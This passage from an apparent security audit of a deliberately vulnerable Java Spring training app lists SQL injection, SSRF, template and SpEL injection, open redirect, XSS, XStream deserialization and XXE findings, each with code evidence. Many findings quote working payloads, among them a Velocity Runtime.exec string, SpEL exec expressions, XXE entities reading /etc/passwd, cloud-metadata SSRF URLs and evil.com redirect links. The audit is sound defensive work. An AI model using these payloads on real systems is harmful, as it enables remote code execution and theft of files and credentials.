- **Explanation**: The `sort` parameter is injected into an `ORDER BY` clause, which cannot be parameterized with `?` and is therefore interpolated with `${}` in the mapper. `GET /sqli/mybatis/orderby/vuln03?sort=id desc--` demonstrates comment-based injection; an attacker can use conditional expressions such as `sort=(select 1 from information_schema.tables where ...)` or `if(1=1,id,username)` for boolean-based blind extraction of arbitrary database content.

### [MEDIUM] Blacklist-based SQL filter used as the only defense for ORDER BY input
- **File**: `src/main/java/org/joychou/controller/SQLI.java:242`
- **CWE**: CWE-184
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/sec04")
public List<User> mybatisOrderBySec04(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(SecurityUtil.sqlFilter(sort));
}
```
- **Explanation**: The "secure" variant still relies on `SecurityUtil.sqlFilter`, a blacklist-style keyword filter, and still passes the value into the `${}`-interpolated mapper method `findByUserNameVuln03`. Blacklist filtering of SQL keywords is inherently bypassable (case mixing, inline comments `/**/`, encoding, alternative whitespace/operators, or payloads that need no keywords at all such as `if(1=1,...)`/`(case when ... then ... end)`), so injection remains possible. The correct fix is an allowlist of permitted column names (or a fixed set of ORDER BY variants), not keyword blacklisting.

### [MEDIUM] Sensitive credential data returned directly in HTTP responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The JDBC endpoints build the response body from the `username` and `password` columns of the `users` table and return it verbatim to the caller, and the same `User` objects (containing the password field) are serialized by the MyBatis endpoints. Combined with the injection flaws above, this allows an attacker to retrieve plaintext/stored credentials for every account in the system, enabling account takeover of all users.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery via `URLConnection` with unrestricted URL scheme
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The attacker fully controls the `url` parameter and it is passed straight into a URL connection with no scheme, host or IP validation (no `SecurityUtil.isHttp` check, no SSRF hook). Because `java.net.URL` supports `file:`, `ftp:`, `jar:`, `netdoc:` etc., a request such as `GET /ssrf/urlConnection/vuln?url=file:///etc/passwd` reads local files and returns their content to the attacker. With `http://`/`https://` the attacker can also reach internal-only hosts (e.g. `http://127.0.0.1:8080/actuator/env`, cloud metadata `http://169.254.169.254/latest/meta-data/iam/`) — the response body is echoed back, giving full read access to internal services.

### [CRITICAL] Local File Disclosure / SSRF via `openStream` (arbitrary protocol handler)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    int length;
    byte[] bytes = new byte[1024];
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
```
- **Explanation**: The user-supplied URL is opened with `URL.openStream()` without any protocol or destination restriction, and the raw bytes are streamed back to the client. `GET /ssrf/openStream?url=file:///etc/passwd` (as documented in the code comment) discloses arbitrary local files, and `url=http://169.254.169.254/...` or any internal service performs a blind-to-non-blind SSRF with the response body returned.

### [CRITICAL] SSRF in `HttpURLConnection` vulnerable endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: Same as above — an unauthenticated, unvalidated URL is fetched and the response is returned to the caller. The attacker can read local files via `file://`, and reach internal network services / cloud metadata endpoints, using the server as a proxy.

### [CRITICAL] SSRF in Hutool `HttpUtil.get` endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `cn.hutool.http.HttpUtil.get(url)` performs a GET to any attacker-chosen URL with no allow-list/deny-list of hosts or IP ranges. The response body is returned, enabling internal service scanning, metadata credential theft, and access to otherwise unreachable internal endpoints.

### [HIGH] SSRF via `RestTemplate` endpoints (no destination validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints pass the caller-supplied URL directly into a `RestTemplate` request with no validation of scheme/host/IP. `vuln2` additionally follows redirects by default, so an initially "safe" external URL can redirect to `http://127.0.0.1:...`. The response body is returned to the attacker, allowing internal API access and metadata endpoint data exfiltration.

### [HIGH] SSRF via Apache HttpAsyncClient endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The URL is used to build an async HTTP client request with no host/IP filtering, so the server can be made to issue requests to internal hosts and the response content is returned to the caller.

### [HIGH] DNS rebinding / TOCTOU bypass in DNS-rebinding endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-367
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The URL is validated in one resolution step and then fetched in a separate step, so the DNS answer used for validation can differ from the one used for the actual connection. An attacker controlling DNS with a TTL of 0 (first lookup returns a public IP, second lookup returns `127.0.0.1` or a private range) passes the check and then connects to an internal address, bypassing the SSRF filter. Additionally, `networkaddress.cache.negative.ttl` is globally mutated for the whole JVM, weakening DNS caching behaviour for the entire application.

### [MEDIUM] HTTP Response Splitting / Header Injection via attacker-controlled filename
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123`
- **CWE**: CWE-113
- **Evidence**:
```java
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The `Content-Disposition` header value is derived directly from the user-supplied `url` parameter and is written into the response header without sanitisation. A URL containing CR/LF sequences (e.g. `url=http://x/a%0d%0aSet-Cookie:%20a=b`) injects additional response headers (or splits the response body), enabling cookie/header injection and response splitting attacks against the client.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) via Apache Velocity allowing arbitrary command execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is bound directly from the HTTP query string and passed unsanitized to `Velocity.evaluate()`, which compiles and executes it as a Velocity template. Velocity's default `SecureUberspector`/introspection settings (and the "latest version still has this problem" as the comment itself notes) permit reflective access to Java classes, so an attacker can reach `java.lang.Runtime` and execute OS commands. The payload documented in the file's own Javadoc is a working exploit:

```
GET /ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22open%20-a%20Calculator%22)
```

Any unauthenticated client able to reach this endpoint achieves remote code execution with the privileges of the application process (shell access, file read/write, reverse shells, credential theft). Even without the reflective gadget chain, Velocity's `$` directives allow arbitrary expression evaluation and DoS (e.g. nested loops/`#foreach` over huge ranges). The fix is to never pass user input as the template source: render a fixed template and pass user data only as context variables, or use a sandboxed/allow-listed introspector configuration.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Remote Code Execution via SpEL Injection (unrestricted expression evaluation)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The HTTP request parameter `value` is passed directly to `SpelExpressionParser.parseExpression()` and evaluated with `getValue()`, which uses a default `StandardEvaluationContext`. This context permits type references (`T(...)`), constructor invocation, and static method calls, so an attacker can achieve arbitrary code execution, e.g. `value=T(java.lang.Runtime).getRuntime().exec('calc')` or `T(java.lang.ProcessBuilder).newInstance().start()`. The result is also returned to the caller, enabling data exfiltration (e.g. reading environment/system properties via `T(java.lang.System).getenv()`).

### [CRITICAL] Remote Code Execution via SpEL Injection with StandardEvaluationContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: The user-supplied `value` is parsed as a SpEL template and evaluated against an explicitly constructed `StandardEvaluationContext`, which allows type references, method invocation, and bean access. An attacker sends `value=#{T(java.lang.Runtime).getRuntime().exec('id')}` (the `#{...}` wrapper is required by `TemplateParserContext`) to run OS commands on the server with the application's privileges, or `#{T(java.lang.System).getenv()}` to dump secrets. The evaluation result is echoed back in the HTTP response, making exploitation trivial to verify. This endpoint should use `SimpleEvaluationContext` (as done in `spel_sec`) or avoid evaluating user input at all.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via unvalidated `redirect:` view name
- **File**: `src/main/java/org/oychou/controller/URLRedirect.java:32`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the `redirect:` view name with no whitelist/host validation (unlike the `sendRedirect/sec` handler which calls `SecurityUtil.checkURL`). An attacker can craft a link such as `http://localhost:8080/urlRedirect/redirect?url=http://evil.com/phish` (or `//evil.com`, `https://trusted.example@evil.com`) and Spring will issue an HTTP 302 to the attacker-controlled host. Victims following the trusted-domain link are silently redirected to phishing/malware pages, enabling credential harvesting and OAuth token theft in flows that trust the redirect origin.

### [HIGH] Open redirect via `Location` response header injection
- **File**: `src/main/java/org/oychou/controller/URLRedirect.java:42`
- **CWE**: CWE-601
- **Evidence**:
```java
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
    response.setHeader("Location", url);
}
```
- **Explanation**: The user-supplied `url` parameter is written verbatim into the `Location` header of a 301 response with no validation. `GET /urlRedirect/setHeader?url=http://evil.com` produces a permanent redirect to any external site. Because 301 responses are cached aggressively by browsers, this is even harder for victims to detect and can be used for long-lived phishing redirection. Additionally, if the container does not filter CR/LF in header values, the value can also be used for HTTP response splitting (header injection).

### [HIGH] Open redirect via `response.sendRedirect`
- **File**: `src/main/java/org/oychou/controller/URLRedirect.java:54`
- **CWE**: CWE-601
- **Evidence**:
```java
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url); // 302 redirect
}
```
- **Explanation**: `url` is passed straight to `HttpServletResponse.sendRedirect()` with no whitelist check, so `GET /urlRedirect/sendRedirect?url=https://attacker.example/login` redirects the user off-site. This is the classic open redirect used in phishing and in bypassing `Referer`/origin-based trust checks on downstream applications.

### [MEDIUM] Unvalidated server-side forward to attacker-controlled internal path
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66`
- **CWE**: CWE-441
- **Evidence**:
```java
public static void forward(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    RequestDispatcher rd = request.getRequestDispatcher(url);
    try {
        rd.forward(request, response);
    } catch (Exception e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: Although the comment claims this is "safe", the forwarded path is fully attacker-controlled. `GET /urlRedirect/forward?url=/admin/deleteAll` (or any internal-only endpoint, including `/WEB-INF/` views, actuator endpoints, or REST controllers) causes the request to be dispatched internally with the original request's attributes and credentials. This bypasses URL-pattern based access control (Spring Security filter rules, servlet-mapping restrictions) and can reach administrative functionality that is not exposed via direct HTTP routing, effectively an internal access-control bypass / SSRF-into-self primitive. The path should be restricted to a fixed whitelist of permitted internal paths.

### [LOW] Missing parameter validation / unhandled null leads to unhandled exception (DoS)
- **File**: `src/main/java/org/oychou/controller/URLRedirect.java:43`
- **CWE**: CWE-476
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: `url` is not declared as a required parameter here (no `@RequestParam`), so a request without `url` yields `null`. `setHeader("Location", null)` and `sendRedirect(null)` throw a `NullPointerException`/illegal-argument, producing a 500 error and a stack trace in the logs (`e.printStackTrace()` at line 72 also leaks internal details to stdout). This is a minor availability and information-disclosure issue.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unsanitized request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:27`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is echoed back into the HTTP response body with no output encoding or sanitization (the `encode()` helper exists in the class but is only used by `/xss/safe`). Any attacker-controlled value such as `<script>alert(document.cookie)</script>` is reflected verbatim. If the response is served with an HTML content type (or the response is rendered/embedded by a page, proxy, or client that interprets the body as HTML — e.g. `text/html` negotiated via `Accept`, or the value injected into an HTML page by a front-end), the payload executes in the victim's browser in the context of the application origin, allowing session/cookie theft, CSRF-token exfiltration and arbitrary actions as the victim. The endpoint is publicly reachable at `/xss/reflect` with no authentication or CSRF protection.

### [MEDIUM] Stored XSS via unencoded cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:40`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: `store` writes the attacker-supplied `xss` parameter directly into the `xss` cookie without encoding, and `show` reads the cookie back and returns it unencoded. The attacker plants a persistent payload (`GET /xss/stored/store?xss=<script>alert(1)</script>`), which is stored in the victim's browser and later served back by `/xss/stored/show`; the payload executes whenever the stored value is rendered as HTML by the application or any consumer of that cookie, giving persistent script execution in the victim's session. The cookie is also created without `HttpOnly`/`Secure` flags, so it is readable by injected JavaScript and sent over plaintext HTTP.

### [LOW] Session cookie created without HttpOnly/Secure attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The cookie is instantiated with the deprecated two-argument `Cookie` constructor, so `HttpOnly` and `Secure` are never set. The cookie value is therefore accessible to client-side JavaScript (`document.cookie`) and is transmitted over unencrypted connections, enabling cookie theft through XSS or network interception.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream Deserialization Allows Remote Code Execution (CVE-2021-21351 / XStream RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:27`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-502 combined with CWE-20
- **Evidence**:
```java
    @PostMapping("/xstream")
    public String parseXml(HttpServletRequest request) throws Exception {
        String xml = WebUtils.getRequestBody(request);
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
        return "xstream";
    }
```
- **Explanation**: The controller reads the raw HTTP request body and passes it directly to `XStream.fromXML()` after explicitly granting `AnyTypePermission.ANY`, which disables XStream's type-allowlist security framework entirely (this permission overrides the default deny-by-default policy introduced in 1.4.7+ and is honored by all versions). Consequently, an unauthenticated attacker who can reach `POST /xstream` can submit a crafted XML payload containing any Java gadget class present on the classpath (e.g. `java.lang.ProcessBuilder`, `javax.script.ScriptEngineManager`, `java.rmi.server.UnicastRemoteObject`, `com.sun.rowset.JdbcRowSetImpl` for JNDI/Log4Shell-style exploitation, or Spring/Tomcat gadget chains). XStream will instantiate these types and invoke their setters/fields via reflection, yielding arbitrary command execution on the server under the application's OS account.

  The in-code comment claims the "fix" is to update XStream to 1.4.11, but the code does not pin or enforce any version, and even with 1.4.11+ the `AnyTypePermission.ANY` line nullifies the security framework that the upgrade introduces — so the endpoint remains fully exploitable. The fix is to remove `addPermission(AnyTypePermission.ANY)` and instead configure an explicit allow-list (`xstream.allowTypesByWildcard(new String[]{"org.joychou.dao.**"})` / `xstream.addPermission(NoTypePermission.NONE)` plus `allowTypes`), and/or upgrade to a current XStream release (1.4.20+/1.4.21) where the default deny policy applies.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection via unconfigured XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The parser is created with default settings, so DOCTYPE declarations and external general/parameter entities are enabled. An attacker who can POST to `/xxe/xmlReader/vuln` submits a body such as:
```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>
```
The parser resolves the external entity, allowing local file disclosure and SSRF to internal hosts (the entity can point to `http://169.254.169.254/...` for cloud metadata). The same request body is fully attacker-controlled via `WebUtils.getRequestBody(request)`.

### [HIGH] XXE injection via JDOM2 SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated without disabling DTDs/external entities. POSTing a payload with an external entity to `/xxe/SAXBuilder/vuln` causes the server to fetch `file://` or `http://` resources and expand them into the parsed document (file read, SSRF, potential DoS via recursive entity expansion / billion laughs).

### [HIGH] XXE injection via dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `SAXReader` is used with default (unsafe) settings, so external entities are resolved. A crafted POST body to `/xxe/SAXReader/vuln` yields arbitrary local file disclosure and/or SSRF from the server.

### [HIGH] XXE injection via SAXParserFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No entity-expansion restrictions are configured on the factory or parser. An attacker posting a DOCTYPE with an external entity to `/xxe/SAXParser/vuln` can read local files (e.g. `/etc/passwd`, application config with credentials) and make outbound HTTP requests from the server.

### [HIGH] XXE injection via Apache Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` uses a default SAX parser with external entities enabled. A POST to `/xxe/Digester/vuln` containing an external entity declaration results in server-side file disclosure / SSRF.

### [HIGH] XXE injection in DocumentBuilder endpoint with content reflection
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml

// 遍历xml节点name和value
StringBuilder buf = new StringBuilder();
NodeList rootNodeList = document.getChildNodes();
...
return buf.toString();
```
- **Explanation**: The factory is left with default settings (DTDs and external entities enabled) and the parsed entity content is echoed back in the HTTP response. This is a full out-of-band-free XXE: POSTing
```xml
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r><a>&xxe;</a></r>
```
to `/xxe/DocumentBuilder/vuln` returns the file content directly to the attacker. It also enables SSRF (entity pointing to an internal URL) and DoS via entity expansion.

### [HIGH] XInclude-based XXE / SSRF in DocumentBuilder XInclude endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Enabling XInclude lets the attacker pull in external resources without any entity declaration:
```xml
<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></r>
```
POSTed to `/xxe/DocumentBuilder/xinclude/vuln`, this yields local file disclosure and SSRF (e.g. `href="http://169.254.169.254/latest/meta-data/"`).

### [MEDIUM] "Fixed" XInclude endpoint remains exploitable (incomplete XXE remediation)
- **File**: `src/main/java/org/joychou/controller/XXE.java:317`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();

dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```
- **Explanation**: The hardening only disables DOCTYPE/external entities; `setXIncludeAware(true)` is still enabled, so `/xxe/DocumentBuilder/xinclude/sec` remains vulnerable to XInclude-based file read/SSRF exactly as the "vuln" variant. The fix must also call `dbf.setXIncludeAware(false)` (and/or `setFeature("http://apache.org/xml/features/xinclude/overrides/...")`/block external XInclude) to be effective.

### [HIGH] XXE injection via SAXParser-derived XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No secure-processing features are set on the factory or the reader. A crafted POST to `/xxe/XMLReader/vuln` with an external entity declaration causes server-side file disclosure and SSRF.

### [MEDIUM] XXE via XMLBeam XPath projection of XML request body (CVE-2018-1259 pattern)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: `@RequestBody UserPayload` with `@XBRead("//userName")` causes Spring's XMLBeam converter to parse the request body as XML using a default (unsafe) XML parser. With vulnerable xmlbeam/Spring Data versions (CVE-2018-1259), an attacker posting XML containing an external entity to `/xxe/xmlbeam/vuln` can trigger XXE (file disclosure/SSRF), and the resolved entity value is even reflected in the response string.

### [LOW] Detailed exception information returned to the client
- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: Raw exception messages (including parser errors that may contain file paths, system details and stack information) are returned to the caller, aiding reconnaissance and disclosing internal implementation details.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection when parsing uploaded OOXML workbook
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The uploaded file is parsed directly by `XSSFWorkbook(InputStream)` with the default (non-hardened) XML parsing configuration. The file's own comment states that POI ≤ 3.10 is vulnerable to XXE and that the fix requires POI ≥ 3.15. In vulnerable POI versions the underlying XML parsing of the OOXML package parts (and the `poi-ooxml-schemas`/`xmlbeans` layer) does not disable DTD processing and external entity resolution. An attacker can therefore upload a crafted `.xlsx` whose internal XML parts contain a DOCTYPE with an external entity, e.g.:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
```
When the workbook is read, the entity is resolved by the XML parser, allowing local file disclosure (and, if the parser resolves `http://` entities, SSRF / out-of-band data exfiltration via a callback URL). The parsed content is then echoed back in the HTTP response body, so leaked file contents can be read directly from the response. Fix: upgrade to POI ≥ 3.15 (or ≥ 5.x) and/or explicitly harden the parser (`DocumentBuilderFactory` with `disallow-doctype-decl`, `external-general-entities=false`, `external-parameter-entities=false`, `setExpandEntityReferences(false)`) before any XML part is parsed.

### [MEDIUM] Uncontrolled resource consumption / denial of service via crafted OOXML (zip bomb, entity expansion)
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:45-46`
- **CWE**: CWE-409
- **Evidence**:
```java
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The multipart upload is streamed straight into `XSSFWorkbook` with no size limit, no entry-count limit on the ZIP container, and no timeout. An `.xlsx` file is a ZIP archive, so an attacker can upload a small "zip bomb" (nested archives with extreme compression ratio) or a workbook containing huge/many rows, or XML with recursive entity expansion ("billion laughs"), causing the server thread to consume excessive CPU/memory and possibly exhaust the heap or the thread pool, resulting in denial of service for the application. The file comment itself notes that POI ≤ 3.14 is also affected by a DoS issue. Fix: enforce upload size limits (e.g. `spring.servlet.multipart.max-file-size`), validate the archive entry count/expanded size before parsing, and upgrade POI to a patched version.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE (XML External Entity) via untrusted XLSX upload parsed by vulnerable xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The uploaded file's content is handed straight to `com.monitorjbl.xlsx.StreamingReader` (xlsx-streamer). In versions prior to 2.1.0 the library parses the OOXML parts (`xl/workbook.xml`, `xl/worksheets/sheet*.xml`, `xl/sharedStrings.xml`) with a SAX/DOM parser that does not disable DTDs and external general/parameter entities. A malicious `.xlsx` is simply a ZIP archive, so an attacker can craft one whose worksheet XML contains an external entity declaration, e.g.:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<worksheet><sheetData><row><c t="inlineStr"><is><t>&xxe;</t></is></c></row></sheetData></worksheet>
```

Uploading such a file to `/xlsx-streamer/readxlsx` causes the parser to resolve the entity while the workbook is being loaded, yielding local file disclosure (`/etc/passwd`, application configuration, credentials) or SSRF to internal hosts (`http://169.254.169.254/...` for cloud metadata) and potential out-of-band exfiltration through parameter entities. The `main()` method at line 41 has the same flaw with a local `poc.xlsx`. Remediation as indicated in the file header: upgrade `monitorjbl:xlsx-streamer` to 2.1.0 or later (or pre-validate the archive and reject entries containing a `DOCTYPE`/entity declarations).

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials for in-memory user accounts
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:109`
- **CWE**: CWE-798
- **Evidence**:
```java
    @Autowired
    public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
    }
```
